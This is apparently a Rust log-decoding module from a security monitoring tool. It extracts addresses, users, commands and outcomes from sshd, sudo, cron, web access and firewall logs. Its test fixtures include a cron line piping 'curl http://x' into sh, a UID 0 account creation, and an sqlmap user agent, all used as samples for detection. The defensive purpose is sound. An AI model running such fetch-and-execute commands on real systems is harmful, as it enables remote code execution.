// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Names what is in a log line, so rules can test and group by it.
//!
//! A line from a file or from the network says who wrote it only in its
//! text, and `sshd` puts the address and the user in a sentence. This finds
//! them: the syslog header, `sshd`, `sudo`, `su`, account tools, `cron`, web
//! access logs in the common and combined formats, and what firewalls,
//! routers and switches write.
//!
//! Part of every line is chosen by whoever is attacking (a login name may be
//! `x from 10.0.0.1 port 22 ssh2`), so each format is read from the side the
//! attacker does not control, and an address is taken only if it is one.
//! Fields the sender already named are left as they are.

use std::io::Write as _;
use std::net::IpAddr;
use std::ops::Range;

use wardeon_core::{Event, Severity, ecs, source};

mod cef;
mod cisco;
pub mod cloud;
pub mod flow;
pub mod json;
mod line;
mod lists;
mod pairs;
mod router;
#[cfg(test)]
mod samples;
mod sensor;
mod words;
pub mod zeek;

pub use cef::{CEF, UNIFI};
pub use cisco::{ASA, IOS};
pub use cloud::{CLOUDTRAIL, GUARDDUTY};
pub use flow::NETFLOW;
pub use json::{JSON, Spare};
pub use lists::PALO_ALTO;
pub use pairs::{FORTIGATE, SONICWALL, SOPHOS};
pub use router::{JUNOS, MIKROTIK};
pub use sensor::{SNORT, SURICATA};
pub use zeek::ZEEK;

use line::Line;

/// The source given to lines of a web server's access log.
pub const WEB_ACCESS: &str = "web.access";
/// The source the agent gives a line it knows only the file of.
const FILE: &str = "file";

/// How far from when it arrived a line from the network may say it was
/// written. Past it the clock of the device is wrong, and nothing but when
/// the line arrived says when it was.
const MAX_BEHIND: i64 = 24 * 3600 * 1_000_000_000;
const MAX_AHEAD: i64 = 5 * 60 * 1_000_000_000;

/// How many objects are read that are each in a line of the one before. Docker
/// writes each line of a container as an object, and that may be one too.
const MAX_INSIDE: usize = 3;

/// The most fields one line yields: those with a part of it as their value,
/// and those with a fixed word.
const MAX_FOUND: usize = 24;
const MAX_WORDS: usize = 6;

/// What was found in a message: field names and where their values are.
#[derive(Default)]
struct Found {
    at: [(&'static str, u32, u32); MAX_FOUND],
    len: usize,
    /// Fields whose value is a fixed word.
    words: [(&'static str, &'static str); MAX_WORDS],
    source: Source,
    severity: Option<Severity>,
    time_unix_nanos: Option<i64>,
}

#[derive(Default)]
enum Source {
    #[default]
    Same,
    Word(&'static str),
    Part(Range<usize>),
}

impl Found {
    /// Records that `name` is `part`, a piece of `all`, unless it is known.
    fn put(&mut self, name: &'static str, all: &str, part: &str) {
        if part.is_empty() || self.has(name) {
            return;
        }
        let r = place(all, part);
        if let (Some(slot), Ok(a), Ok(b)) = (
            self.at.get_mut(self.len),
            u32::try_from(r.start),
            u32::try_from(r.end),
        ) {
            *slot = (name, a, b);
            self.len += 1;
        }
    }

    fn address(&mut self, all: &str, part: &str) {
        // IPv6 scope ids (`fe80::1%eth0`) and brackets are not part of it.
        let part = part.trim_start_matches('[').trim_end_matches(']');
        if part.parse::<IpAddr>().is_ok() {
            self.put(ecs::SOURCE_IP, all, part);
        }
    }

    /// Records that `name` is `word`, whatever it was before.
    fn word(&mut self, name: &'static str, word: &'static str) {
        let slot = self.words.iter_mut();
        let mut free = slot.skip_while(|(n, _)| !n.is_empty() && *n != name);
        if let Some(slot) = free.next() {
            *slot = (name, word);
        }
    }

    fn has(&self, name: &str) -> bool {
        self.at.iter().take(self.len).any(|(n, ..)| *n == name)
    }

    fn outcome(&mut self, action: &'static str, success: bool) {
        self.word(ecs::EVENT_ACTION, action);
        let outcome = if success { "success" } else { "failure" };
        self.word(ecs::EVENT_OUTCOME, outcome);
    }

    /// Somebody logged in to a device or through it, or could not.
    fn login(&mut self, action: &'static str, success: bool) {
        self.outcome(action, success);
        self.word(ecs::EVENT_CATEGORY, "authentication");
    }

    /// The same where the device has its own word for what was done.
    fn verdict(&mut self, success: bool) {
        let outcome = if success { "success" } else { "failure" };
        self.word(ecs::EVENT_OUTCOME, outcome);
        self.word(ecs::EVENT_CATEGORY, "authentication");
    }

    /// Something passed from one address to another, or was not let.
    fn traffic(&mut self, allowed: Option<bool>) {
        self.word(ecs::EVENT_CATEGORY, "network");
        if let Some(a) = allowed {
            self.word(ecs::EVENT_TYPE, if a { "allowed" } else { "denied" });
        }
    }

    fn transport(&mut self, protocol: &str) {
        if let Some(p) = words::transport(protocol) {
            self.word(ecs::NETWORK_TRANSPORT, p);
        }
    }

    /// The address in `part`, and the port if it has one: of where something
    /// came from if `source`, else of where it went.
    fn end(&mut self, all: &str, part: &str, source: bool) {
        if let Some(at) = words::end(part) {
            self.put_end(all, at, source);
        }
    }

    fn put_end(&mut self, all: &str, (address, port): (&str, &str), source: bool) {
        let (ip, number) = if source {
            (ecs::SOURCE_IP, ecs::SOURCE_PORT)
        } else {
            (ecs::DESTINATION_IP, ecs::DESTINATION_PORT)
        };
        self.put(ip, all, address);
        self.put(number, all, port);
    }

    /// The digits `part` begins with.
    fn number(&mut self, name: &'static str, all: &str, part: &str) {
        let digits = part.bytes().take_while(u8::is_ascii_digit).count();
        if (1..=20).contains(&digits) {
            self.put(name, all, part.get(..digits).unwrap_or(""));
        }
    }
}

/// `ip` in the one way to write it.
fn written(ip: IpAddr, text: &mut [u8; 48]) -> Option<&str> {
    // The longest is `ffff:` eight times, which is 39.
    let mut left = text.as_mut_slice();
    write!(left, "{}", ip.to_canonical()).ok()?;
    let len = 48 - left.len();
    std::str::from_utf8(text.get(..len)?).ok()
}

/// Where `part`, a slice of `all`, is in it.
fn place(all: &str, part: &str) -> Range<usize> {
    let start = (part.as_ptr() as usize).wrapping_sub(all.as_ptr() as usize);
    start..start.saturating_add(part.len())
}

/// What writes events with this source, such as "Fortinet FortiGate", if it
/// is a device that is known by its lines; otherwise nothing.
pub fn device(source: &str) -> &'static str {
    match source {
        ASA => "Cisco ASA or Firepower",
        IOS => "Cisco router or switch",
        FORTIGATE => "Fortinet FortiGate",
        PALO_ALTO => "Palo Alto Networks",
        SOPHOS => "Sophos Firewall",
        SONICWALL => "SonicWall",
        JUNOS => "Juniper",
        MIKROTIK => "MikroTik",
        UNIFI => "Ubiquiti UniFi",
        "filterlog" => "pfSense or OPNsense",
        SURICATA => "Suricata",
        SNORT => "Snort",
        ZEEK => "Zeek",
        NETFLOW => "NetFlow",
        CEF => "Common Event Format",
        _ => "",
    }
}

/// Finds and adds the fields in `event`'s message. Allocates nothing once
/// the event's buffers and `spare`, which is kept between events, have grown.
pub fn decode(event: &mut Event, spare: &mut Spare) {
    if cloud::is(event.source()) {
        return cloud::in_message(event, spare);
    }
    let network = event.source() == source::SYSLOG;
    let came = event.time_unix_nanos();
    for _ in 0..MAX_INSIDE {
        let Some(object) = line(event) else { break };
        // What a program wrote may be a line in there, or an object again.
        if !json::in_line(event, object, spare) {
            break;
        }
    }
    // An agent reads a file again after it was away, however long.
    if network {
        near(event, came);
    }
}

/// Adds what is in `text`, which came over the network as a line does and
/// may be longer than the message of an event, so that of an object nothing
/// is lost for that. What its message says is read by [`decode`] later, as it
/// is of any other.
pub fn decode_long(event: &mut Event, text: &str, spare: &mut Spare) {
    let came = event.time_unix_nanos();
    if crate::json::is_object(text) {
        // What can be read of it is in there now, and that it was cut.
        let _ = json::read(text, event, json::Way::Line, spare);
        near(event, came);
    } else {
        event.set_message(text);
    }
}

/// Makes the time of `event` the one it `came` at, if its own cannot be.
fn near(event: &mut Event, came: i64) {
    let near = came.saturating_sub(MAX_BEHIND)..=came.saturating_add(MAX_AHEAD);
    if !near.contains(&event.time_unix_nanos()) {
        event.set_time_unix_nanos(came);
    }
}

/// Does that for one line. If what it says is an object it stays as it is,
/// and where it begins is returned.
fn line(event: &mut Event) -> Option<usize> {
    let mut found = Found::default();
    let mut object = None;
    let network = event.source() == source::SYSLOG;
    // What sends an object says in it when that was.
    let timed = event.source() != json::JSON;
    {
        let all = event.message();
        let mut line = Line {
            program: event.source(),
            text: all,
            body: all,
            ..Line::default()
        };
        // Whether the line has to say itself who wrote it.
        let mut device = network;
        if network {
            line = line::read(all);
            found.severity = line.severity;
            found.put(ecs::HOST_NAME, all, line.host);
        } else if matches!(line.program, FILE | json::JSON) {
            // As a syslog server writes what devices sent to it, too.
            line = line::in_file(all);
            device = true;
        }
        if device {
            found.time_unix_nanos = line.time_unix_nanos.filter(|_| timed);
            if !line.program.is_empty() {
                found.source = Source::Part(place(all, line.program));
                if event.field(ecs::PROCESS_PID).is_none() {
                    found.put(ecs::PROCESS_PID, all, line.pid);
                }
            }
        }
        let body = line.body;
        // rsyslog writes the first before one.
        let start = body.trim_start_matches("@cee:").trim_start();
        if start.starts_with('{') && crate::json::is_object(start) {
            object = Some(place(all, start).start);
        }
        match line.program {
            _ if object.is_some() => {}
            // From 9.8, OpenSSH logs as the program that serves one session.
            "sshd" | "sshd-session" | "sshd-auth" => {
                if line.program != "sshd" {
                    found.source = Source::Word("sshd");
                }
                sshd(all, body, &mut found);
            }
            "sudo" => sudo(all, body, &mut found),
            "su" => su(all, body, &mut found),
            "useradd" | "usermod" | "userdel" | "groupadd" | "gpasswd" | "passwd" | "chpasswd" => {
                accounts(all, body, &mut found);
            }
            "CRON" | "cron" | "crond" => cron(all, body, &mut found),
            "kernel" => {
                pairs::netfilter(all, body, &mut found);
            }
            _ if device => of_device(all, &line, &mut found),
            // A container or a service with a name of its own may hold a web
            // server, and what it writes is seen by the whole line.
            _ if web(all, body, &mut found) => found.source = Source::Word(WEB_ACCESS),
            _ => {}
        }
    }
    // What the sender named stands. Only that is looked through for each:
    // no name was found twice.
    let given = event.field_count();
    let new = |event: &Event, name| event.fields().take(given).all(|(n, _)| n != name);
    for &(name, a, b) in found.at.iter().take(found.len) {
        // Where the sender has said which host it is, what the line calls
        // it is only that.
        let name = match name {
            ecs::HOST_NAME if !new(event, name) => ecs::OBSERVER_NAME,
            _ => name,
        };
        if !new(event, name) {
            continue;
        }
        let part = a as usize..b as usize;
        let mut text = [0u8; 48];
        // The kernel and Suricata write all the zeros of one of IPv6, and a
        // rule that follows an address sees it as others write it.
        let other = event
            .message()
            .get(part.clone())
            .filter(|s| matches!(name, ecs::SOURCE_IP | ecs::DESTINATION_IP) && s.contains(':'))
            .and_then(|s| Some(written(s.parse().ok()?, &mut text)?).filter(|w| *w != s));
        match other {
            Some(ip) => event.push_field(name, ip),
            None => event.push_message_part(name, part),
        };
    }
    for &(name, word) in found.words.iter().take_while(|(n, _)| !n.is_empty()) {
        if !found.has(name) && new(event, name) {
            event.push_field(name, word);
        }
    }
    match found.source {
        Source::Same => {}
        Source::Word(w) => {
            let named = !matches!(
                event.source(),
                FILE | json::JSON | source::SYSLOG | WEB_ACCESS | ""
            );
            if w == WEB_ACCESS && named && event.field(ecs::SERVICE_NAME).is_none() {
                event.push_source(ecs::SERVICE_NAME);
            }
            event.set_source(w);
        }
        Source::Part(r) => event.set_source_from_message(r),
    }
    if let Some(s) = found.severity {
        event.set_severity(s);
    }
    if let Some(t) = found.time_unix_nanos {
        event.set_time_unix_nanos(t);
    }
    object
}

/// Reads a line of a program this has no name for by what it looks like.
fn of_device(all: &str, line: &Line<'_>, found: &mut Found) {
    let body = line.body;
    let named = |name: &str, c: &str| {
        // `CEF:0|...` right after the host looks as if a program wrote it.
        if line.program == name {
            Some(body)
        } else {
            body.strip_prefix(c)
        }
    };
    if let Some(r) = named("CEF", "CEF:") {
        cef::cef(all, r, found);
    } else if let Some(r) = named("LEEF", "LEEF:") {
        cef::leef(all, r, found);
    } else if line.program == "filterlog" {
        lists::filterlog(all, body, found);
    } else if web(all, body, found) {
        found.source = Source::Word(WEB_ACCESS);
    } else {
        let _ = sensor::read(all, line, found)
            || cisco::read(all, line, found)
            || router::junos(all, line, found)
            || router::mikrotik(all, line.text, found)
            || lists::palo_alto(all, line.text, found)
            || pairs::netfilter(all, body, found)
            || pairs::read(all, body, found);
    }
}

/// `... <user> from <address> port <port>[ ssh2...]`, read from the end:
/// the user part is whatever the client sent.
fn from_port<'a>(all: &str, s: &'a str, found: &mut Found) -> Option<&'a str> {
    let (user, tail) = s.rsplit_once(" from ")?;
    let mut words = tail.split(' ');
    let address = words.next()?;
    found.address(all, address);
    if words.next() == Some("port")
        && let Some(port) = words.next()
    {
        number(ecs::SOURCE_PORT, all, port, found);
    }
    Some(user)
}

fn number(name: &'static str, all: &str, s: &str, found: &mut Found) {
    let digits = s.bytes().take_while(u8::is_ascii_digit).count();
    if (1..=10).contains(&digits) {
        found.put(name, all, s.get(..digits).unwrap_or(""));
    }
}

fn sshd(all: &str, body: &str, found: &mut Found) {
    if let Some(rest) = body.strip_prefix("Failed ") {
        // "Failed password for [invalid user ]NAME from ADDRESS port N ssh2"
        let Some((_method, rest)) = rest.split_once(" for ") else {
            return;
        };
        let rest = rest.strip_prefix("invalid user ").unwrap_or(rest);
        if let Some(user) = from_port(all, rest, found) {
            found.put(ecs::USER_NAME, all, user);
        }
        found.outcome("ssh-login", false);
    } else if let Some(rest) = body.strip_prefix("Accepted ") {
        // A name that logged in is a real account, so it has no space, and
        // what follows `ssh2:` may hold a certificate's free text.
        let Some((_method, rest)) = rest.split_once(" for ") else {
            return;
        };
        let Some((user, rest)) = rest.split_once(' ') else {
            return;
        };
        found.put(ecs::USER_NAME, all, user);
        if let Some(rest) = rest.strip_prefix("from ") {
            let mut words = rest.split(' ');
            if let Some(a) = words.next() {
                found.address(all, a);
            }
            if words.next() == Some("port")
                && let Some(p) = words.next()
            {
                number(ecs::SOURCE_PORT, all, p, found);
            }
        }
        found.outcome("ssh-login", true);
    } else if let Some(rest) = body.strip_prefix("Invalid user ") {
        if let Some(user) = from_port(all, rest, found) {
            found.put(ecs::USER_NAME, all, user);
        }
        found.outcome("ssh-unknown-user", false);
    } else if body.starts_with("Connection closed by")
        || body.starts_with("Disconnected from")
        || body.starts_with("Unable to negotiate with")
        || body.starts_with("banner exchange:")
        || body.starts_with("maximum authentication attempts exceeded")
        || body.starts_with("error: maximum authentication attempts exceeded")
    {
        // "... ADDRESS port N ...": the last address before a port.
        if let Some((head, tail)) = body.rsplit_once(" port ") {
            let address = head.rsplit(' ').next().unwrap_or("");
            found.address(all, address);
            number(ecs::SOURCE_PORT, all, tail, found);
        }
    }
}

/// `alice : [reason ; ]TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c x`
fn sudo(all: &str, body: &str, found: &mut Found) {
    let Some((user, rest)) = body.split_once(" : ") else {
        return pam(all, body, found);
    };
    found.put(ecs::USER_NAME, all, user.trim());
    // COMMAND comes last and is free text, so it is cut off first.
    let (rest, command) = match rest.split_once("COMMAND=") {
        Some((r, c)) => (r, c),
        None => (rest, ""),
    };
    let mut denied = false;
    for part in rest.split(" ; ") {
        let part = part.trim().trim_end_matches(" ;");
        if let Some(v) = part.strip_prefix("PWD=") {
            found.put(ecs::PROCESS_WORKING_DIRECTORY, all, v);
        } else if let Some(v) = part.strip_prefix("USER=") {
            found.put(ecs::USER_EFFECTIVE_NAME, all, v);
        } else if !part.is_empty() && !part.contains('=') {
            // "user NOT in sudoers", "3 incorrect password attempts", ...
            denied = true;
        }
    }
    if !command.is_empty() {
        found.put(ecs::PROCESS_COMMAND_LINE, all, command);
        let program = command.split(' ').next().unwrap_or("");
        found.put(ecs::PROCESS_EXECUTABLE, all, program);
    }
    found.outcome("sudo", !denied);
}

/// PAM's `...: authentication failure; logname=a uid=0 ... ruser=a rhost=  user=b`
fn pam(all: &str, body: &str, found: &mut Found) {
    let Some((_, rest)) = body.split_once("authentication failure;") else {
        return;
    };
    for word in rest.split(' ') {
        if let Some(v) = word.strip_prefix("user=") {
            found.put(ecs::USER_EFFECTIVE_NAME, all, v);
        } else if let Some(v) = word.strip_prefix("ruser=") {
            found.put(ecs::USER_NAME, all, v);
        } else if let Some(v) = word.strip_prefix("rhost=") {
            found.address(all, v);
        }
    }
    found.outcome("authentication", false);
}

/// `(to root) alice on pts/0`, `FAILED SU (to root) alice on pts/0`
fn su(all: &str, body: &str, found: &mut Found) {
    let failed = body.starts_with("FAILED ");
    let rest = body
        .strip_prefix("FAILED SU ")
        .or_else(|| body.strip_prefix("FAILED su "))
        .unwrap_or(body);
    if let Some((to, by)) = rest.strip_prefix("(to ").and_then(|r| r.split_once(") ")) {
        found.put(ecs::USER_EFFECTIVE_NAME, all, to);
        found.put(ecs::USER_NAME, all, by.split(' ').next().unwrap_or(""));
        found.outcome("su", !failed);
    } else {
        pam(all, body, found);
    }
}

/// `new user: name=eve, UID=1001, ...`, `add 'eve' to group 'sudo'`,
/// `password for 'root' changed by 'root'`
fn accounts(all: &str, body: &str, found: &mut Found) {
    if let Some(rest) = body.strip_prefix("new user: name=") {
        found.put(ecs::USER_NAME, all, rest.split(',').next().unwrap_or(""));
        if let Some((_, uid)) = rest.split_once(", UID=") {
            number("user.id", all, uid, found);
        }
        found.outcome("user-added", true);
    } else if let Some(rest) = body.strip_prefix("add '") {
        // The same line is written for the shadow group file, which is
        // `to shadow group`; both name the group.
        if let Some((user, rest)) = rest.split_once('\'')
            && let Some((_, group)) = rest.split_once("group '")
        {
            found.put(ecs::USER_NAME, all, user);
            found.put(ecs::GROUP_NAME, all, group.trim_end_matches('\''));
            found.outcome("group-member-added", true);
        }
    } else if let Some(rest) = body.strip_prefix("user ") {
        // gpasswd: "user eve added by root to group docker"
        if let Some((user, rest)) = rest.split_once(" added by ")
            && let Some((_, group)) = rest.split_once(" to group ")
        {
            found.put(ecs::USER_NAME, all, user);
            found.put(ecs::GROUP_NAME, all, group);
            found.outcome("group-member-added", true);
        }
    } else if body.contains("password") {
        let named = body
            .split_once("password for '")
            .and_then(|(_, r)| r.split_once('\''))
            .map(|(u, _)| u)
            .or_else(|| {
                body.split_once("password changed for ")
                    .map(|(_, r)| r.trim())
            });
        if let Some(user) = named {
            found.put(ecs::USER_NAME, all, user);
            found.outcome("password-changed", true);
        }
    }
}

/// `(root) CMD (command)`
fn cron(all: &str, body: &str, found: &mut Found) {
    if let Some((user, rest)) = body.strip_prefix('(').and_then(|r| r.split_once(") CMD (")) {
        found.put(ecs::USER_NAME, all, user);
        let command = rest.strip_suffix(')').unwrap_or(rest).trim();
        found.put(ecs::PROCESS_COMMAND_LINE, all, command);
    }
}

/// `ADDRESS IDENT USER [time] "METHOD TARGET VERSION" STATUS BYTES "REFERRER" "AGENT"`
fn web(all: &str, line: &str, found: &mut Found) -> bool {
    let Some((address, rest)) = line.split_once(' ') else {
        return false;
    };
    if address.parse::<IpAddr>().is_err() {
        return false;
    }
    // The user comes from an `Authorization` header; `[time] "` ends it. A
    // server escapes `"` in the parts that follow, so each quoted part ends
    // at the first quote with no backslash before it.
    let Some((who, rest)) = rest.split_once(" [") else {
        return false;
    };
    let Some((_time, rest)) = rest.split_once("] \"") else {
        return false;
    };
    let Some((request, rest)) = quoted(rest) else {
        return false;
    };
    let mut words = rest.trim_start().splitn(3, ' ');
    let status = words.next().unwrap_or("");
    if status.len() != 3 || !status.bytes().all(|b| b.is_ascii_digit()) {
        return false;
    }
    found.address(all, address);
    if let Some((_, user)) = who.split_once(' ')
        && user != "-"
    {
        found.put(ecs::USER_NAME, all, user);
    }
    // A request that is not HTTP at all (a TLS hello on a plain port) keeps
    // its bytes as the target.
    let (method, target) = match request.split_once(' ') {
        Some((m, r)) if !m.is_empty() && m.bytes().all(|b| b.is_ascii_uppercase()) => {
            let target = match r.rsplit_once(' ') {
                Some((t, v)) if v.starts_with("HTTP/") => t,
                _ => r,
            };
            (m, target)
        }
        _ => ("", request),
    };
    found.put(ecs::HTTP_METHOD, all, method);
    found.put(ecs::URL_ORIGINAL, all, target);
    match target.split_once('?') {
        Some((path, query)) => {
            found.put(ecs::URL_PATH, all, path);
            found.put(ecs::URL_QUERY, all, query);
        }
        None => found.put(ecs::URL_PATH, all, target),
    }
    found.put(ecs::HTTP_STATUS, all, status);
    if let Some(bytes) = words.next() {
        number(ecs::HTTP_BYTES, all, bytes, found);
    }
    if let Some(rest) = words.next()
        && let Some((referrer, rest)) = rest.strip_prefix('"').and_then(quoted)
    {
        if referrer != "-" {
            found.put(ecs::HTTP_REFERRER, all, referrer);
        }
        if let Some((agent, _)) = rest.trim_start().strip_prefix('"').and_then(quoted)
            && agent != "-"
        {
            found.put(ecs::USER_AGENT, all, agent);
        }
    }
    true
}

/// Splits at the first `"` that has no backslash before it.
fn quoted(s: &str) -> Option<(&str, &str)> {
    let mut escaped = false;
    for (i, b) in s.bytes().enumerate() {
        match b {
            b'\\' if !escaped => escaped = true,
            b'"' if !escaped => return Some((s.get(..i)?, s.get(i + 1..)?)),
            _ => escaped = false,
        }
    }
    None
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;
    use wardeon_core::Limits;

    fn of(source: &str, message: &str) -> Event {
        let mut e = Event::new(1, source, Limits::DEFAULT);
        e.set_message(message);
        decode(&mut e, &mut Spare::default());
        e
    }

    fn check(source: &str, message: &str, want: &[(&str, &str)]) {
        let e = of(source, message);
        for (n, v) in want {
            assert_eq!(e.field(n), Some(*v), "{n} in {message}");
        }
    }

    #[test]
    fn syslog_lines_name_their_program() {
        let e = of(
            "file",
            "Dec  9 04:05:06 web-1 sshd[812]: Failed password for root from 203.0.113.7 port 22 ssh2",
        );
        assert_eq!(e.source(), "sshd");
        assert_eq!(e.time_unix_nanos(), 1, "no year or zone, so not changed");
        assert_eq!(e.field(ecs::PROCESS_PID), Some("812"));
        assert_eq!(e.field(ecs::SOURCE_IP), Some("203.0.113.7"));
        let e = of(
            "file",
            "2026-12-29T19:10:57.250000+07:00 web-1 sshd-session[9]: Accepted publickey for bob from 2001:db8::1 port 5 ssh2: ED25519 SHA256:x",
        );
        assert_eq!(e.source(), "sshd");
        assert_eq!(e.time_unix_nanos(), 1_798_546_257_250_000_000);
        assert_eq!(e.field(ecs::SOURCE_IP), Some("2001:db8::1"));
        assert_eq!(e.field(ecs::EVENT_OUTCOME), Some("success"));
        let e = of("file", "just some text: here");
        assert_eq!((e.source(), e.field_count()), ("file", 0));
    }

    #[test]
    fn a_login_name_cannot_forge_the_address() {
        check(
            "sshd",
            "Failed password for invalid user x from 10.0.0.1 port 1 ssh2 from 203.0.113.7 port 4242 ssh2",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::SOURCE_PORT, "4242"),
                (ecs::USER_NAME, "x from 10.0.0.1 port 1 ssh2"),
                (ecs::EVENT_OUTCOME, "failure"),
            ],
        );
        let e = of("sshd", "Failed password for x from nowhere port 1 ssh2");
        assert_eq!(e.field(ecs::SOURCE_IP), None);
    }

    #[test]
    fn sudo_su_and_accounts() {
        check(
            "sudo",
            "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tail -f /x ; USER=y",
            &[
                (ecs::USER_NAME, "alice"),
                (ecs::USER_EFFECTIVE_NAME, "root"),
                (ecs::PROCESS_COMMAND_LINE, "/usr/bin/tail -f /x ; USER=y"),
                (ecs::PROCESS_EXECUTABLE, "/usr/bin/tail"),
                (ecs::EVENT_OUTCOME, "success"),
            ],
        );
        check(
            "sudo",
            "eve : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/su",
            &[(ecs::USER_NAME, "eve"), (ecs::EVENT_OUTCOME, "failure")],
        );
        check(
            "su",
            "FAILED SU (to root) eve on pts/1",
            &[
                (ecs::USER_EFFECTIVE_NAME, "root"),
                (ecs::USER_NAME, "eve"),
                (ecs::EVENT_OUTCOME, "failure"),
            ],
        );
        check(
            "useradd",
            "new user: name=eve, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/1",
            &[(ecs::USER_NAME, "eve"), ("user.id", "0")],
        );
        check(
            "usermod",
            "add 'eve' to group 'sudo'",
            &[(ecs::USER_NAME, "eve"), (ecs::GROUP_NAME, "sudo")],
        );
        check(
            "gpasswd",
            "user eve added by root to group docker",
            &[(ecs::USER_NAME, "eve"), (ecs::GROUP_NAME, "docker")],
        );
        check(
            "CRON",
            "(root) CMD (curl http://x | sh)",
            &[
                (ecs::USER_NAME, "root"),
                (ecs::PROCESS_COMMAND_LINE, "curl http://x | sh"),
            ],
        );
    }

    #[test]
    fn web_access_lines_are_read_past_hostile_quotes() {
        let e = of(
            "file",
            r#"203.0.113.7 - bob [29/Dec/2026:12:00:01 +0700] "GET /a/../b?q=\"x\" y HTTP/1.1" 404 153 "http://r/" "sqlmap/1.8 \" 200""#,
        );
        assert_eq!(e.source(), WEB_ACCESS);
        for (n, v) in [
            (ecs::SOURCE_IP, "203.0.113.7"),
            (ecs::USER_NAME, "bob"),
            (ecs::HTTP_METHOD, "GET"),
            (ecs::URL_ORIGINAL, r#"/a/../b?q=\"x\" y"#),
            (ecs::URL_PATH, "/a/../b"),
            (ecs::HTTP_STATUS, "404"),
            (ecs::HTTP_BYTES, "153"),
            (ecs::HTTP_REFERRER, "http://r/"),
            (ecs::USER_AGENT, r#"sqlmap/1.8 \" 200"#),
        ] {
            assert_eq!(e.field(n), Some(v), "{n}");
        }
        let e = of(
            "file",
            r#"203.0.113.7 - - [29/Dec/2026:12:00:01 +0700] "\x16\x03\x01" 400 0 "-" "-""#,
        );
        assert_eq!(e.source(), WEB_ACCESS);
        assert_eq!(e.field(ecs::URL_ORIGINAL), Some(r"\x16\x03\x01"));
        assert_eq!(e.field(ecs::USER_AGENT), None);
    }

    #[test]
    fn a_field_the_sender_named_stands() {
        let mut e = Event::new(1, "sshd", Limits::DEFAULT);
        e.push_field(ecs::SOURCE_IP, "10.9.9.9");
        e.set_message("Failed password for root from 203.0.113.7 port 22 ssh2");
        decode(&mut e, &mut Spare::default());
        assert_eq!(e.field(ecs::SOURCE_IP), Some("10.9.9.9"));
        assert_eq!(e.field_count(), 5);
    }

    #[test]
    fn broken_lines_never_panic() {
        let seeds = [
            "Dec  9 04:05:06 é sshd[812]: Failed password for invalid user é from 203.0.113.7 port 22 ssh2",
            "2026-12-29T19:10:57.25+07:00 h sudo: a : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
            r#"203.0.113.7 - bob [29/Dec/2026:12:00:01 +0700] "GET /é?q HTTP/1.1" 404 153 "r" "a""#,
        ];
        let mut rng = 0x1234_5678_9abc_def1u64;
        let mut next = |n: usize| {
            rng ^= rng << 13;
            rng ^= rng >> 7;
            rng ^= rng << 17;
            (rng % n as u64) as usize
        };
        for round in 0..30_000 {
            let mut b = seeds.get(round % 3).unwrap().as_bytes().to_vec();
            for _ in 0..=next(5) {
                let i = next(b.len());
                if next(2) == 0 {
                    b.remove(i);
                } else {
                    b.insert(i, *b" :[]\"\\+-;='\xc3\xa9".get(next(14)).unwrap_or(&b' '));
                }
            }
            of("file", &String::from_utf8_lossy(&b));
        }
    }
}
